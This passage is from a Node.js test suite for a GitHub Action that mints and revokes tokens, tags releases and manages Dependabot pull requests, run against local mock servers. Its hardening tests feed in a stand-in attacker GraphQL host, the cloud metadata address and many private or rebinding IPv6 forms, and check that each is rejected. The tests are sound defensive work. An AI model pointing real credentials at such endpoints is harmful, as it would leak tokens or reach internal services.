/**
 * Copyright (c) 2026 Eggy
 * @author Muhammad Rendra <https://github.com/mnrendra>
 * @license MIT
 */
import assert from "node:assert/strict";
import { execFileSync, spawn, spawnSync } from "node:child_process";
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";

const ROOT_DIR = resolve(dirname(fileURLToPath(import.meta.url)), "..");
const MAIN_ENTRY = join(ROOT_DIR, "action", "main.mjs");
const POST_ENTRY = join(ROOT_DIR, "action", "post.mjs");
const HEAD_SHA = "1".repeat(40);
const FAKE_JWT = "eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiJyZXBvOm1ucmVuZHJhL2RlbW8ifQ.c2lnbmF0dXJl";
const MINTED_TOKEN = "ghs_unifiedActionToken0123456789abcdef";

function runNodeScript(entryPath, env) {
  return new Promise((resolveRun, rejectRun) => {
    const child = spawn(process.execPath, [entryPath], {
      env,
      stdio: ["ignore", "pipe", "pipe"],
    });
    let stdout = "";
    let stderr = "";
    child.stdout.setEncoding("utf8");
    child.stderr.setEncoding("utf8");
    child.stdout.on("data", (c) => (stdout += c));
    child.stderr.on("data", (c) => (stderr += c));
    child.on("error", rejectRun);
    child.on("close", (status) => resolveRun({ status, stdout, stderr }));
  });
}

function parseRunnerFile(content) {
  const result = {};
  const lines = content.split(/\r?\n/);
  for (let i = 0; i < lines.length; i += 1) {
    const line = lines[i];
    if (!line) continue;
    const delimMatch = line.match(/^([^<]+)<<(.+)$/);
    if (!delimMatch) continue;
    const [, key, delim] = delimMatch;
    const buf = [];
    for (i += 1; i < lines.length && lines[i] !== delim; i += 1) {
      buf.push(lines[i]);
    }
    result[key] = buf.join("\n");
  }
  return result;
}

async function withMockServer(handler, fn) {
  const requests = [];
  const server = createServer((req, res) => {
    let raw = "";
    req.on("data", (c) => (raw += c));
    req.on("end", () => {
      const parsed = raw ? JSON.parse(raw) : null;
      requests.push({
        method: req.method || "GET",
        url: req.url || "/",
        auth: String(req.headers.authorization || ""),
        body: parsed,
      });
      handler(req, res, parsed);
    });
  });

  await new Promise((r) => server.listen(0, "127.0.0.1", r));
  const { port } = server.address();
  const origin = `http://127.0.0.1:${port}`;
  try {
    await fn(origin, requests);
  } finally {
    await new Promise((r) => server.close(r));
  }
}

test("action.yml complies with GitHub Marketplace constraints and wires main + post node24 entrypoints", () => {
  const actionYml = readFileSync(join(ROOT_DIR, "action.yml"), "utf8");
  const nameMatch = actionYml.match(/^name:\s*"([^"]+)"/m);
  const authorMatch = actionYml.match(/^author:\s*"([^"]+)"/m);
  const descMatch = actionYml.match(/^description:\s*"([^"]+)"/m);
  assert.equal(nameMatch?.[1], "Eggysh GitOps");
  assert.equal(authorMatch?.[1], "Eggy");
  assert.match(actionYml, /^branding:\s*\r?\n\s+icon:\s*"send"\r?\n\s+color:\s*"red"/m);
  assert.ok(descMatch?.[1] && descMatch[1].length > 10 && descMatch[1].length < 125);
  assert.match(actionYml, /using:\s*"node24"/);
  assert.match(actionYml, /main:\s*"action\/main\.mjs"/);
  assert.match(actionYml, /post:\s*"action\/post\.mjs"/);
  assert.match(actionYml, /post-if:\s*"always\(\)"/);
});

test("Unified Action supports 'token' mode + post-job revocation and single-step OIDC 'release' + 'issue' modes", async () => {
  const tmp = mkdtempSync(join(tmpdir(), "eggy-app-action-"));
  let revokedTokens = 0;
  const createdGitTags = [];

  try {
    await withMockServer(
      (req, res, body) => {
        const url = req.url || "/";
        res.setHeader("Content-Type", "application/json");

        if (url.startsWith("/oidc?")) {
          res.writeHead(200);
          res.end(JSON.stringify({ value: FAKE_JWT }));
          return;
        }
        if (url === "/token" && req.method === "POST") {
          res.writeHead(200);
          res.end(
            JSON.stringify({
              token: MINTED_TOKEN,
              expires_at: "2026-12-07T10:00:00Z",
              repository: "mnrendra/demo",
            })
          );
          return;
        }
        if (url === "/installation/token" && req.method === "DELETE") {
          revokedTokens += 1;
          res.writeHead(204);
          res.end();
          return;
        }
        if (url === `/repos/mnrendra/demo/commits/${HEAD_SHA}`) {
          res.writeHead(200);
          res.end(
            JSON.stringify({
              parents: [{}, {}],
              commit: {
                message: "release: v0.1.0 (#4)\n\nInitial unified release.",
                committer: { date: "2026-12-07T08:00:00Z" },
                verification: { verified: true, reason: "valid" },
              },
            })
          );
          return;
        }
        if (url.startsWith("/repos/mnrendra/demo/tags?")) {
          res.writeHead(200);
          res.end(JSON.stringify([]));
          return;
        }
        if (url.startsWith(`/repos/mnrendra/demo/commits?sha=${HEAD_SHA}`)) {
          res.writeHead(200);
          res.end(
            JSON.stringify([
              { sha: HEAD_SHA, commit: { message: "feat: unify actions (#2)" }, parents: [{}] },
            ])
          );
          return;
        }
        if (url === "/repos/mnrendra/demo/git/tags" && req.method === "POST") {
          assert.fail("POST /git/tags must not be called because GitHub leaves bot annotated tags unsigned");
        }
        if (url.startsWith("/repos/mnrendra/demo/git/ref/tags/") && req.method === "GET") {
          res.writeHead(404);
          res.end(JSON.stringify({ message: "Not Found" }));
          return;
        }
        if (url === "/repos/mnrendra/demo/git/refs" && req.method === "POST") {
          if (typeof body.ref === "string" && body.ref.startsWith("refs/tags/")) {
            assert.equal(body.sha, HEAD_SHA, "tag ref must point directly to the GitHub-signed commit SHA");
            createdGitTags.push(body.ref.slice("refs/tags/".length));
          }
          res.writeHead(201);
          res.end(JSON.stringify({ ref: body.ref, object: { sha: body.sha, type: "commit" } }));
          return;
        }
        if (url === "/repos/mnrendra/demo/releases" && req.method === "POST") {
          res.writeHead(201);
          res.end(JSON.stringify({ html_url: "https://github.com/mnrendra/demo/releases/tag/v0.1.0" }));
          return;
        }
        if (url === "/repos/mnrendra/demo/git/ref/heads/dev") {
          res.writeHead(200);
          res.end(JSON.stringify({ object: { sha: HEAD_SHA } }));
          return;
        }
        if (url === "/repos/mnrendra/demo/git/ref/heads/feat/init-feat") {
          res.writeHead(404);
          res.end(JSON.stringify({}));
          return;
        }
        if (url.startsWith("/repos/mnrendra/demo/issues/1/comments")) {
          res.writeHead(req.method === "POST" ? 201 : 200);
          res.end(JSON.stringify(req.method === "POST" ? { id: 1 } : []));
          return;
        }
        if (url === "/graphql" && req.method === "POST") {
          res.writeHead(200);
          res.end(
            JSON.stringify({
              data: { createLinkedBranch: { linkedBranch: { ref: { name: "feat/init-feat" } } } },
            })
          );
          return;
        }

        res.writeHead(404);
        res.end(JSON.stringify({ message: `Unhandled ${req.method} ${url}` }));
      },
      async (origin) => {
        // 1. `mode: token` + `action/post.mjs` revocation
        const outTokenPath = join(tmp, "out-token.txt");
        const stateTokenPath = join(tmp, "state-token.txt");
        writeFileSync(outTokenPath, "");
        writeFileSync(stateTokenPath, "");

        const tokenRun = await runNodeScript(MAIN_ENTRY, {
          PATH: process.env.PATH,
          INPUT_MODE: "token",
          "INPUT_BROKER-URL": origin,
          ACTIONS_ID_TOKEN_REQUEST_URL: `${origin}/oidc?foo=1`,
          ACTIONS_ID_TOKEN_REQUEST_TOKEN: "oidc_req_tok",
          GITHUB_REPOSITORY: "mnrendra/demo",
          GITHUB_OUTPUT: outTokenPath,
          GITHUB_STATE: stateTokenPath,
        });
        assert.equal(tokenRun.status, 0, tokenRun.stderr);
        assert.match(tokenRun.stdout, /::add-mask::ghs_unifiedActionToken/);
        const tokenOutputs = parseRunnerFile(readFileSync(outTokenPath, "utf8"));
        assert.equal(tokenOutputs.mode, "token");
        assert.equal(tokenOutputs.token, MINTED_TOKEN);
        assert.equal(tokenOutputs.repository, "mnrendra/demo");
        const savedState = parseRunnerFile(readFileSync(stateTokenPath, "utf8"));
        assert.equal(savedState.token, MINTED_TOKEN);

        const postRun = await runNodeScript(POST_ENTRY, {
          PATH: process.env.PATH,
          STATE_token: savedState.token,
          STATE_timeout_ms: savedState.timeout_ms,
          GITHUB_API_URL: origin,
        });
        assert.equal(postRun.status, 0, postRun.stderr);
        assert.equal(revokedTokens, 1);

        // 2. Single-step `mode: auto` on `push` to `main` -> auto-exchanges OIDC token AND publishes signed release!
        const outRelPath = join(tmp, "out-rel.txt");
        const stateRelPath = join(tmp, "state-rel.txt");
        const relEventPath = join(tmp, "event-rel.json");
        writeFileSync(outRelPath, "");
        writeFileSync(stateRelPath, "");
        writeFileSync(relEventPath, JSON.stringify({ deleted: false }));

        const relRun = await runNodeScript(MAIN_ENTRY, {
          PATH: process.env.PATH,
          "INPUT_BROKER-URL": origin,
          ACTIONS_ID_TOKEN_REQUEST_URL: `${origin}/oidc?bar=2`,
          ACTIONS_ID_TOKEN_REQUEST_TOKEN: "oidc_req_tok",
          GITHUB_EVENT_NAME: "push",
          GITHUB_EVENT_PATH: relEventPath,
          GITHUB_REPOSITORY: "mnrendra/demo",
          GITHUB_REF: "refs/heads/main",
          GITHUB_SHA: HEAD_SHA,
          GITHUB_API_URL: origin,
          GITHUB_SERVER_URL: origin,
          GITHUB_OUTPUT: outRelPath,
          GITHUB_STATE: stateRelPath,
        });
        assert.equal(relRun.status, 0, relRun.stderr);
        const relOutputs = parseRunnerFile(readFileSync(outRelPath, "utf8"));
        assert.equal(relOutputs.mode, "release");
        assert.equal(relOutputs.version, "0.1.0");
        assert.equal(relOutputs.tag, "v0.1.0");
        assert.equal(relOutputs["major-tag"], "v0");
        assert.equal(relOutputs["minor-tag"], "v0.1");
        assert.equal(relOutputs.token, undefined);
        assert.deepEqual(createdGitTags, ["v0.1.0", "v0", "v0.1"]);

        // 3. `mode: auto` on `issues` with explicit `github-token` (no OIDC needed)
        const outIssuePath = join(tmp, "out-issue.txt");
        const issueEventPath = join(tmp, "event-issue.json");
        writeFileSync(outIssuePath, "");
        writeFileSync(
          issueEventPath,
          JSON.stringify({
            repository: { node_id: "R_1" },
            issue: {
              number: 1,
              node_id: "I_1",
              title: "feat: init feat",
              author_association: "OWNER",
            },
          })
        );

        const issueRun = await runNodeScript(MAIN_ENTRY, {
          PATH: process.env.PATH,
          "INPUT_GITHUB-TOKEN": "ghs_explicitToken0123456789abcdef",
          GITHUB_EVENT_NAME: "issues",
          GITHUB_EVENT_PATH: issueEventPath,
          GITHUB_REPOSITORY: "mnrendra/demo",
          GITHUB_API_URL: origin,
          GITHUB_GRAPHQL_URL: `${origin}/graphql`,
          GITHUB_SERVER_URL: origin,
          GITHUB_OUTPUT: outIssuePath,
        });
        assert.equal(issueRun.status, 0, issueRun.stderr);
        const issueOutputs = parseRunnerFile(readFileSync(outIssuePath, "utf8"));
        assert.equal(issueOutputs.mode, "issue");
        assert.equal(issueOutputs.branch, "feat/init-feat");

        // 4. `.github/eggy.json` with `gitopsMode: "app"` causes Unified Action (`mode: auto`) to skip duplicate execution!
        const outSkipPath = join(tmp, "out-skip.txt");
        writeFileSync(outSkipPath, "");
        await withMockServer(
          (req, res) => {
            res.setHeader("Content-Type", "application/json");
            if ((req.url || "").startsWith("/repos/mnrendra/demo/contents/.github/eggy.json")) {
              res.writeHead(200);
              res.end(
                JSON.stringify({
                  type: "file",
                  encoding: "base64",
                  content: Buffer.from(JSON.stringify({ gitopsMode: "app" }), "utf8").toString(
                    "base64"
                  ),
                })
              );
              return;
            }
            res.writeHead(404);
            res.end(JSON.stringify({}));
          },
          async (innerOrigin) => {
            const skipRun = await runNodeScript(MAIN_ENTRY, {
              PATH: process.env.PATH,
              "INPUT_GITHUB-TOKEN": "ghs_explicitToken0123456789abcdef",
              GITHUB_EVENT_NAME: "issues",
              GITHUB_EVENT_PATH: issueEventPath,
              GITHUB_REPOSITORY: "mnrendra/demo",
              GITHUB_API_URL: innerOrigin,
              GITHUB_SERVER_URL: innerOrigin,
              GITHUB_OUTPUT: outSkipPath,
            });
            assert.equal(skipRun.status, 0, skipRun.stderr);
            const skipOutputs = parseRunnerFile(readFileSync(outSkipPath, "utf8"));
            assert.equal(skipOutputs.skipped, "gitops-mode-app");
          }
        );

        // 5. `.github/eggy.json` with `"hotfixBranch": "hotfix/v*"` & `"gitopsMode": "actions"` succeeds without crashing and validates `*-breaking/` & `hotfix/v*`
        const outHfIssuePath = join(tmp, "out-hf-issue.txt");
        writeFileSync(outHfIssuePath, "");
        await withMockServer(
          (req, res, body) => {
            const url = req.url || "/";
            res.setHeader("Content-Type", "application/json");
            if (url.startsWith("/repos/mnrendra/demo/contents/.github/eggy.json")) {
              res.writeHead(200);
              res.end(
                JSON.stringify({
                  type: "file",
                  encoding: "base64",
                  content: Buffer.from(
                    JSON.stringify({
                      gitopsMode: "actions",
                      mainBranch: "main",
                      devBranch: "dev",
                      releaseBranch: "release/v*",
                      hotfixBranch: "hotfix/v*",
                    }),
                    "utf8"
                  ).toString("base64"),
                })
              );
              return;
            }
            if (url === "/repos/mnrendra/demo/git/ref/heads/hotfix/v0.1.1") {
              res.writeHead(200);
              res.end(JSON.stringify({ object: { sha: HEAD_SHA } }));
              return;
            }
            if (url === "/repos/mnrendra/demo/git/ref/heads/fix/urgent-auth") {
              res.writeHead(404);
              res.end(JSON.stringify({}));
              return;
            }
            if (url === "/graphql" && req.method === "POST") {
              res.writeHead(200);
              res.end(
                JSON.stringify({
                  data: { createLinkedBranch: { linkedBranch: { ref: { name: "fix/urgent-auth" } } } },
                })
              );
              return;
            }
            if (url.startsWith("/repos/mnrendra/demo/issues/7/comments")) {
              res.writeHead(req.method === "POST" ? 201 : 200);
              res.end(JSON.stringify(req.method === "POST" ? { id: 7 } : []));
              return;
            }
            res.writeHead(200);
            res.end(JSON.stringify(body || {}));
          },
          async (hfOrigin) => {
            const hfEventPath = join(tmp, "event-hf-issue.json");
            writeFileSync(
              hfEventPath,
              JSON.stringify({
                action: "opened",
                repository: { node_id: "R_1" },
                issue: {
                  number: 7,
                  node_id: "I_7",
                  title: "fix: urgent auth",
                  body: "<!-- eggy-task-base: hotfix/v0.1.1 -->\nEmergency hotfix",
                  author_association: "OWNER",
                },
              })
            );
            const hfRun = await runNodeScript(MAIN_ENTRY, {
              PATH: process.env.PATH,
              "INPUT_GITHUB-TOKEN": "ghs_explicitToken0123456789abcdef",
              GITHUB_EVENT_NAME: "issues",
              GITHUB_EVENT_PATH: hfEventPath,
              GITHUB_REPOSITORY: "mnrendra/demo",
              GITHUB_API_URL: hfOrigin,
              GITHUB_GRAPHQL_URL: `${hfOrigin}/graphql`,
              GITHUB_SERVER_URL: hfOrigin,
              GITHUB_OUTPUT: outHfIssuePath,
            });
            assert.equal(hfRun.status, 0, hfRun.stderr);
            const hfOutputs = parseRunnerFile(readFileSync(outHfIssuePath, "utf8"));
            assert.equal(hfOutputs.branch, "fix/urgent-auth");
          }
        );
      }
    );
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("runIssueMode reuses existing branch when <!-- eggy-existing-branch: ... --> marker is present and runPrCloseMode cleans closed dependabot branches", async () => {
  const tmp = mkdtempSync(join(tmpdir(), "eggy-gitops-leak-"));
  const deletedRefs = [];
  const createdRefs = [];
  try {
    await withMockServer(
      async (req, res) => {
        let raw = "";
        for await (const chunk of req) raw += chunk;
        const body = raw ? JSON.parse(raw) : null;
        if (req.url === "/graphql") {
          const query = String(body?.query || "");
          if (query.includes("linkedBranches")) {
            res.writeHead(200);
            res.end(JSON.stringify({ data: { node: { linkedBranches: { nodes: [] } } } }));
            return;
          }
          if (query.includes("repository(owner:")) {
            res.writeHead(200);
            res.end(JSON.stringify({ data: { repository: { id: "R_1" } } }));
            return;
          }
          res.writeHead(200);
          res.end(JSON.stringify({ data: {} }));
          return;
        }
        if (req.url === "/repos/mnrendra/demo/git/ref/heads/dev" && req.method === "GET") {
          res.writeHead(200);
          res.end(JSON.stringify({ object: { sha: "aaaa1111" } }));
          return;
        }
        if (req.url === "/repos/mnrendra/demo/git/ref/heads/chore/clean-branch" && req.method === "GET") {
          res.writeHead(200);
          res.end(JSON.stringify({ object: { sha: "bbbb2222" } }));
          return;
        }
        if (req.url === "/repos/mnrendra/demo/git/refs" && req.method === "POST") {
          createdRefs.push(body?.ref);
          res.writeHead(201);
          res.end(JSON.stringify({ ref: body?.ref }));
          return;
        }
        if (req.url?.startsWith("/repos/mnrendra/demo/pulls?state=open&head=")) {
          res.writeHead(200);
          res.end(JSON.stringify([]));
          return;
        }
        if (req.url?.startsWith("/repos/mnrendra/demo/pulls?state=open&base=")) {
          res.writeHead(200);
          res.end(JSON.stringify([]));
          return;
        }
        if (req.url?.startsWith("/repos/mnrendra/demo/git/refs/heads/") && req.method === "DELETE") {
          deletedRefs.push(req.url);
          res.writeHead(204);
          res.end();
          return;
        }
        if (req.url?.includes("/comments")) {
          res.writeHead(req.method === "POST" ? 201 : 200);
          res.end(JSON.stringify(req.method === "POST" ? { id: 1 } : []));
          return;
        }
        res.writeHead(200);
        res.end(JSON.stringify({}));
      },
      async (origin) => {
        const outIssuePath = join(tmp, "out-issue.txt");
        writeFileSync(outIssuePath, "");
        const evIssuePath = join(tmp, "ev-issue.json");
        writeFileSync(
          evIssuePath,
          JSON.stringify({
            action: "opened",
            repository: { node_id: "R_1" },
            issue: {
              number: 42,
              node_id: "I_42",
              title: "chore: clean branch",
              body: "Summary\n\n<!-- eggy-existing-branch: chore/clean-branch -->",
              author_association: "OWNER",
            },
          })
        );
        const run1 = await runNodeScript(MAIN_ENTRY, {
          PATH: process.env.PATH,
          "INPUT_GITHUB-TOKEN": "ghs_explicitToken0123456789abcdef",
          GITHUB_EVENT_NAME: "issues",
          GITHUB_EVENT_PATH: evIssuePath,
          GITHUB_REPOSITORY: "mnrendra/demo",
          GITHUB_API_URL: origin,
          GITHUB_GRAPHQL_URL: `${origin}/graphql`,
          GITHUB_SERVER_URL: origin,
          GITHUB_OUTPUT: outIssuePath,
        });
        assert.equal(run1.status, 0, run1.stderr);
        const outputs = parseRunnerFile(readFileSync(outIssuePath, "utf8"));
        assert.equal(outputs.branch, "chore/clean-branch");
        assert.equal(createdRefs.length, 0);

        const evPrClosePath = join(tmp, "ev-pr-close.json");
        writeFileSync(
          evPrClosePath,
          JSON.stringify({
            action: "closed",
            pull_request: {
              number: 9,
              merged: false,
              user: { login: "dependabot[bot]", type: "Bot" },
              head: {
                ref: "dependabot/npm_and_yarn/dev/turbo-2.11.14",
                repo: { full_name: "mnrendra/demo" },
              },
              base: { ref: "dev" },
            },
          })
        );
        const run2 = await runNodeScript(MAIN_ENTRY, {
          PATH: process.env.PATH,
          "INPUT_GITHUB-TOKEN": "ghs_explicitToken0123456789abcdef",
          GITHUB_EVENT_NAME: "pull_request_target",
          GITHUB_EVENT_PATH: evPrClosePath,
          GITHUB_REPOSITORY: "mnrendra/demo",
          GITHUB_API_URL: origin,
          GITHUB_GRAPHQL_URL: `${origin}/graphql`,
          GITHUB_SERVER_URL: origin,
        });
        assert.equal(run2.status, 0, run2.stderr);
        assert.equal(
          deletedRefs.some((u) => u.includes("dependabot/npm_and_yarn/dev/turbo-2.11.14")),
          true
        );

        const countBeforeNullRepo = deletedRefs.length;
        const evNullRepoPath = join(tmp, "ev-pr-close-null.json");
        writeFileSync(
          evNullRepoPath,
          JSON.stringify({
            action: "closed",
            pull_request: {
              number: 10,
              merged: false,
              user: { login: "renovate[bot]", type: "Bot" },
              head: {
                ref: "renovate/pending",
                repo: null,
              },
              base: { ref: "dev" },
            },
          })
        );
        const run3 = await runNodeScript(MAIN_ENTRY, {
          PATH: process.env.PATH,
          "INPUT_GITHUB-TOKEN": "ghs_explicitToken0123456789abcdef",
          GITHUB_EVENT_NAME: "pull_request_target",
          GITHUB_EVENT_PATH: evNullRepoPath,
          GITHUB_REPOSITORY: "mnrendra/demo",
          GITHUB_API_URL: origin,
          GITHUB_GRAPHQL_URL: `${origin}/graphql`,
          GITHUB_SERVER_URL: origin,
        });
        assert.equal(run3.status, 0, run3.stderr);
        assert.equal(deletedRefs.length, countBeforeNullRepo);
      }
    );
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("gitops security hardening: GraphQL host mismatch and private/rebinding broker-url rejected", async () => {
  const { createGitHubClient } = await import("../action/github.mjs");
  const { normalizeBrokerUrl } = await import("../action/oidc.mjs");

  assert.throws(
    () =>
      createGitHubClient({
        token: "ghs_explicitToken0123456789abcdef",
        repository: "eggysh/gitops",
        apiUrl: "https://api.github.com",
        graphqlUrl: "https://attacker.example.com/graphql",
      }),
    /must match GITHUB_API_URL host/
  );
  assert.throws(
    () => normalizeBrokerUrl("https://169.254.169.254"),
    /disallowed private or rebinding host/
  );
});

test("gitops security hardening: trailing root dot and normalized IPv6 private hosts rejected", async () => {
  const { isDisallowedNonLoopbackHost, parseIpv6Groups, validateEndpointUrl } = await import("../action/github.mjs");
  const { normalizeBrokerUrl } = await import("../action/oidc.mjs");

  // Trailing DNS root dots must not bypass suffix checks.
  for (const raw of ["https://10.0.0.1.nip.io.", "https://foo.internal.", "https://10.0.0.1.", "https://printer.local.."]) {
    assert.throws(() => validateEndpointUrl("GITHUB_API_URL", raw), /disallowed private or rebinding host/, raw);
  }
  assert.throws(() => normalizeBrokerUrl("https://127.0.0.1.sslip.io."), /disallowed private or rebinding host/);

  // Node normalizes IPv4-mapped literals to hex groups (e.g. [::ffff:a00:1]); classify by address bits.
  assert.equal(new URL("https://[::ffff:10.0.0.1]").hostname, "[::ffff:a00:1]");
  for (const raw of [
    "https://[::ffff:10.0.0.1]",
    "https://[::ffff:127.0.0.1]",
    "https://[::ffff:169.254.169.254]",
    "https://[::ffff:172.16.0.1]",
    "https://[::ffff:0.0.0.0]",
    "https://[::]",
    "https://[::2]",
    "https://[::10.0.0.1]",
    "https://[64:ff9b::a9fe:a9fe]",
    "https://[2002:a00:1::]",
    "https://[fe90::1]",
    "https://[febf::1]",
    "https://[fec0::1]",
    "https://[fc00::1]",
    "https://[fdff::1]",
    "https://[ff02::1]",
  ]) {
    assert.throws(() => validateEndpointUrl("GITHUB_API_URL", raw), /disallowed private or rebinding host/, raw);
  }
  assert.equal(isDisallowedNonLoopbackHost("::1"), true);
  assert.equal(isDisallowedNonLoopbackHost("fe80::1%eth0"), true);
  assert.equal(isDisallowedNonLoopbackHost("::ffff:192.168.1.1"), true);
  assert.equal(isDisallowedNonLoopbackHost("1:2:3:4:5:6:7:8:9"), true);
  assert.equal(isDisallowedNonLoopbackHost("::ffff:999.0.0.1"), true);
  assert.equal(isDisallowedNonLoopbackHost("1::2::3"), true);
  assert.equal(isDisallowedNonLoopbackHost("::gggg"), true);

  // Public addresses remain allowed.
  for (const raw of [
    "https://api.github.com.",
    "https://8.8.8.8",
    "https://[2606:4700:4700::1111]",
    "https://[::ffff:8.8.8.8]",
    "https://[64:ff9b::808:808]",
    "https://[2002:808:808::]",
    "https://[fe7f::1]",
  ]) {
    assert.doesNotThrow(() => validateEndpointUrl("GITHUB_API_URL", raw), raw);
  }

  assert.deepEqual(parseIpv6Groups("::ffff:10.0.0.1"), [0, 0, 0, 0, 0, 0xffff, 0x0a00, 0x0001]);
  assert.deepEqual(parseIpv6Groups("1:2:3:4:5:6:7:8"), [1, 2, 3, 4, 5, 6, 7, 8]);
  assert.deepEqual(parseIpv6Groups("1:2:3:4:5:6:1.2.3.4"), [1, 2, 3, 4, 5, 6, 0x0102, 0x0304]);
  assert.equal(parseIpv6Groups("1:2:3:4:5:6:7"), null);
  assert.equal(parseIpv6Groups("1:2:3:4::5:6:7:8"), null);
  assert.equal(parseIpv6Groups("10.0.0.1"), null);
});

test("Virtual Draft Pool: security PR auto-retarget main->dev, auto-draft on opened, & bot-aware devQueueLock", async () => {
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const { runPrValidateMode } = await import("../action/handlers.mjs");

  const cfg = resolveRepoEggyConfig(
    JSON.stringify({ mainBranch: "main", devBranch: "dev", devQueueLock: "all" })
  );
  assert.equal(cfg.dependabotMode, "draft-pool");

  const patchCalls = [];
  const gqlCalls = [];
  const commentCalls = [];

  const openPrsOnDev = [
    {
      number: 10,
      title: "chore(deps): bump lodash from 4.17.20 to 4.17.21",
      draft: true,
      base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
      head: { ref: "dependabot/npm_and_yarn/lodash-4.17.21", sha: "botsha1", repo: { full_name: "mnrendra/demo" } },
      user: { login: "dependabot[bot]", type: "Bot" },
    },
    {
      number: 11,
      title: "feat: human feature",
      draft: false,
      body: "Closes #1",
      base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
      head: { ref: "feat/human-feature", sha: "humansha1", repo: { full_name: "mnrendra/demo" } },
      user: { login: "mnrendra", type: "User" },
    },
  ];

  const mockGh = {
    repository: "mnrendra/demo",
    async rest(path, init) {
      const method = init?.method || "GET";
      if (method === "PATCH" && path.startsWith("/repos/mnrendra/demo/pulls/")) {
        patchCalls.push({ path, body: init?.body });
        return { status: 200, ok: true, data: {} };
      }
      if (method === "POST" && path.endsWith("/comments")) {
        commentCalls.push(String(init?.body?.body || ""));
        return { status: 201, ok: true, data: {} };
      }
      if (method === "POST" && path.endsWith("/labels")) {
        return { status: 200, ok: true, data: [] };
      }
      if (path.includes("/pulls?state=open&base=dev")) {
        return { status: 200, ok: true, data: openPrsOnDev };
      }
      if (path === "/repos/mnrendra/demo/pulls/11") {
        return { status: 200, ok: true, data: openPrsOnDev[1] };
      }
      if (path === "/repos/mnrendra/demo/issues/1") {
        return {
          status: 200,
          ok: true,
          data: { number: 1, title: "feat: human feature", state: "open", author_association: "OWNER" },
        };
      }
      if (path.startsWith("/repos/mnrendra/demo/pulls?state=open&per_page=100")) {
        return { status: 200, ok: true, data: openPrsOnDev };
      }
      if (path === "/repos/mnrendra/demo/pulls/11/commits?per_page=100&page=1") {
        return {
          status: 200,
          ok: true,
          data: [{ sha: "humansha1", commit: { message: "feat: human feature" }, parents: [{}] }],
        };
      }
      if (path.includes("/comments")) {
        return { status: 200, ok: true, data: [] };
      }
      return { status: 404, ok: false, data: null };
    },
    async graphql(query) {
      gqlCalls.push(query);
      return { status: 200, ok: true, data: { convertPullRequestToDraft: { pullRequest: { id: "x", isDraft: true } } } };
    },
    async findCommentWithMarker() {
      return null;
    },
    async upsertBotComment() {},
  };

  // 1. Security update PR targeting `main` is retargeted to `dev` and converted to Draft
  await runPrValidateMode(
    mockGh,
    {
      action: "opened",
      pull_request: {
        number: 99,
        node_id: "PR_kwDOSec99",
        title: "chore(deps): bump tar from 6.1.0 to 6.2.1",
        state: "open",
        draft: false,
        base: { ref: "main", repo: { full_name: "mnrendra/demo" } },
        head: { ref: "dependabot/npm_and_yarn/tar-6.2.1", sha: "secsha99", repo: { full_name: "mnrendra/demo" } },
        user: { login: "dependabot[bot]", type: "Bot" },
      },
    },
    cfg
  );
  assert.equal(patchCalls.some((c) => c.path.endsWith("/pulls/99") && c.body?.base === "dev"), true);
  assert.equal(gqlCalls.some((q) => q.includes("convertPullRequestToDraft")), true);
  assert.equal(commentCalls.includes("@dependabot rebase"), true);

  // 2. Human PR #11 is NOT blocked by parked Draft Dependabot PR #10 even when devQueueLock='all'
  await runPrValidateMode(
    mockGh,
    {
      action: "opened",
      pull_request: openPrsOnDev[1],
    },
    cfg
  );
});

test("branch-pool mode in Action: rejects D/F collision, blocks human PR to chore/dependabot, keeps minor/patch Ready & parks major as Draft", async () => {
  const { resolveRepoEggyConfig, validateDependabotPoolBranch } = await import("../action/gitops.mjs");
  const { runPrValidateMode } = await import("../action/handlers.mjs");

  assert.throws(
    () =>
      validateDependabotPoolBranch("dependabot", {
        mainBranch: "main",
        devBranch: "dev",
        hotfixBranch: "hotfix",
      }),
    /collide with bot PR refs/
  );

  const poolCfg = resolveRepoEggyConfig(
    JSON.stringify({ mainBranch: "main", devBranch: "dev", dependabotMode: "branch-pool" })
  );
  assert.equal(poolCfg.dependabotPoolBranch, "chore/dependabot");

  const gqlCalls = [];
  const mockGh = {
    repository: "mnrendra/demo",
    async rest(path) {
      if (path.includes("/pulls?state=open&base=chore%2Fdependabot")) {
        return { status: 200, ok: true, data: [] };
      }
      if (path === "/repos/mnrendra/demo/pulls/31/files?per_page=100") {
        return {
          status: 200,
          ok: true,
          data: [
            {
              filename: "package.json",
              status: "modified",
              patch: '@@ -1,3 +1,3 @@\n-  "lodash": "4.17.20"\n+  "lodash": "4.17.21"',
            },
            { filename: "pnpm-lock.yaml", status: "modified" },
          ],
        };
      }
      if (path === "/repos/mnrendra/demo/pulls/31/commits?per_page=100") {
        return {
          status: 200,
          ok: true,
          data: [
            {
              author: { login: "dependabot[bot]", type: "Bot" },
              committer: { login: "web-flow", type: "User" },
              commit: {
                message: "chore(deps): bump lodash from 4.17.20 to 4.17.21",
                verification: { verified: true },
              },
            },
          ],
        };
      }
      if (path.startsWith("/repos/mnrendra/demo/issues?state=open")) {
        return { status: 200, ok: true, data: [] };
      }
      return { status: 404, ok: false, data: null };
    },
    async graphql(query) {
      gqlCalls.push(query);
      return { status: 200, ok: true, data: { convertPullRequestToDraft: { pullRequest: { id: "x", isDraft: true } } } };
    },
    async findCommentWithMarker() {
      return null;
    },
    async upsertBotComment() {},
  };

  // Human PR targeting chore/dependabot is blocked
  await assert.rejects(
    runPrValidateMode(
      mockGh,
      {
        action: "opened",
        pull_request: {
          number: 30,
          title: "feat: sneak",
          body: "",
          state: "open",
          draft: false,
          base: { ref: "chore/dependabot", repo: { full_name: "mnrendra/demo" } },
          head: { ref: "feat/sneak", sha: "1".repeat(40), repo: { full_name: "mnrendra/demo" } },
          user: { login: "attacker", type: "User" },
        },
      },
      poolCfg
    ),
    /only accepts Pull Requests from/
  );

  // Minor/patch bot PR stays Ready
  await runPrValidateMode(
    mockGh,
    {
      action: "opened",
      pull_request: {
        number: 31,
        node_id: "PR_31",
        title: "chore(deps): bump lodash from 4.17.20 to 4.17.21",
        body: "",
        state: "open",
        draft: false,
